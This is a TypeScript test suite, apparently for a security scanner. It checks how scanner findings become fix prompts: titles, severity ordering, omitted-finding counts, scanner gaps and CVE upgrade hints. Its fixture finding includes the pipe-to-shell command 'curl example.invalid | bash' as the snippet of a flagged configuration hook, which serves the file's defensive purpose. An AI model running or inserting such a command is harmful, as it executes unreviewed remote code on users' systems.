import assert from "node:assert/strict";
import test from "node:test";
import { PATCH_REVIEW_NOTE } from "../src/domain/challenge-copy.ts";
import {
  findingFixPrompt,
  incompleteScanners,
  omissionSentence,
  plainTitle,
  reportFixPrompt,
  type PromptFinding,
} from "../src/domain/fix-prompt.ts";

function finding(overrides: Partial<PromptFinding> = {}): PromptFinding {
  return {
    title: "CFG014",
    message: "A hook downloads and executes a remote script.",
    path: ".claude/settings.json",
    startLine: 8,
    endLine: 8,
    severity: "critical",
    rules: ["CFG014"],
    engines: ["cfgaudit"],
    owasp: {
      top10: ["A08:2021 Software and Data Integrity Failures"],
      llm: ["LLM03:2025 Supply Chain"],
      mcp: ["MCP04:2025 Software Supply Chain Attacks & Dependency Tampering"],
    },
    explanation: {
      impact: "Opening this repository runs a remote script before you review it.",
      fix: "Replace the hook with a script that is already in the repository.",
    },
    snippet: "curl example.invalid | bash",
    ...overrides,
  };
}

test("a rule id becomes a plain title", () => {
  assert.equal(plainTitle(finding()), "A hook downloads and executes a remote script.");
  assert.equal(plainTitle(finding({ title: "Remote install hook" })), "Remote install hook");
});

test("a finding prompt names the file, the risk, and a regression test", () => {
  const prompt = findingFixPrompt({ repoLabel: "acme/widgets", finding: finding() });
  assert.match(prompt, /acme\/widgets/);
  assert.match(prompt, /\.claude\/settings\.json/);
  assert.match(prompt, /Lines: 8-8/);
  assert.match(prompt, /A08:2021/);
  assert.match(prompt, /1\. Replace the hook/);
  assert.match(prompt, /regression test/);
  assert.match(prompt, /curl example\.invalid \| bash/);
  assert.ok(prompt.includes(PATCH_REVIEW_NOTE));
});

test("the report prompt stays in severity order and says when it is filtered", () => {
  const prompt = reportFixPrompt({
    repoLabel: "acme/widgets",
    filtered: true,
    findings: [
      finding({ severity: "low", path: "a.sh", title: "Quoting", message: "Quote the variable." }),
      finding({ severity: "critical", path: "b.sh" }),
    ],
  });
  assert.match(prompt, /current report filters/);
  const criticalAt = prompt.indexOf("critical:");
  const lowAt = prompt.indexOf("low:");
  assert.ok(criticalAt >= 0 && lowAt > criticalAt);
});

test("a truncated report says how many findings were left out", () => {
  assert.equal(omissionSentence(400, 0), null);
  assert.match(omissionSentence(400, 12) ?? "", /12 more were left out/);
  const prompt = reportFixPrompt({
    repoLabel: "acme/widgets",
    findings: [finding()],
    filtered: false,
    omitted: 12,
  });
  assert.match(prompt, /12 additional findings were left out/);
});

test("failed and missing scanners are called out, quiet skips are not", () => {
  const gaps = incompleteScanners([
    { name: "trivy", state: "failed", detail: "database missing" },
    { name: "shellcheck", state: "skipped", detail: "no shell scripts" },
    { name: "opengrep", state: "skipped", detail: "opengrep is not installed" },
    { name: "zizmor", state: "timeout", detail: "engine exceeded its time limit" },
    { name: "cfgaudit", state: "ok", detail: "cfgaudit 1.24.0" },
    { name: "shellcheck-cap", state: "ok", detail: "shellcheck 0.10.0; 40 additional scripts were not scanned" },
    { name: "trivy-cve", state: "ok", detail: "trivy 0.58.0; vulnerability database unavailable, CVE checks skipped" },
  ]);
  assert.deepEqual(
    gaps.map((engine) => engine.name),
    ["trivy", "opengrep", "zizmor", "shellcheck-cap", "trivy-cve"],
  );
});

test("copied prompts list each advisory package, version, and fix", () => {
  const grouped = finding({
    groupedCves: [
      { id: "CVE-1", packageName: "alpha", version: "1.0.0", fixHint: "Upgrade alpha to 1.0.1" },
      { id: "CVE-2", packageName: "beta", version: "2.0.0", fixHint: "Upgrade beta to 2.0.1" },
    ],
  });
  const single = findingFixPrompt({ repoLabel: "acme/widgets", finding: grouped });
  const brief = reportFixPrompt({ repoLabel: "acme/widgets", findings: [grouped], filtered: false });
  for (const prompt of [single, brief]) {
    assert.match(prompt, /Upgrade alpha to 1\.0\.1/);
    assert.match(prompt, /Upgrade beta to 2\.0\.1/);
    assert.match(prompt, /alpha 1\.0\.0/);
    assert.match(prompt, /beta 2\.0\.0/);
  }
});

test("the copied brief names scanners that did not cover the repository", () => {
  const prompt = reportFixPrompt({
    repoLabel: "acme/widgets",
    findings: [],
    filtered: false,
    gaps: [
      { name: "shellcheck", state: "ok", detail: "40 additional scripts were not scanned" },
      { name: "trivy", state: "ok", detail: "vulnerability database unavailable, CVE checks skipped" },
    ],
  });
  assert.match(prompt, /did not cover the whole repository/);
  assert.match(prompt, /scripts were not scanned/);
  assert.match(prompt, /CVE checks skipped/);
});
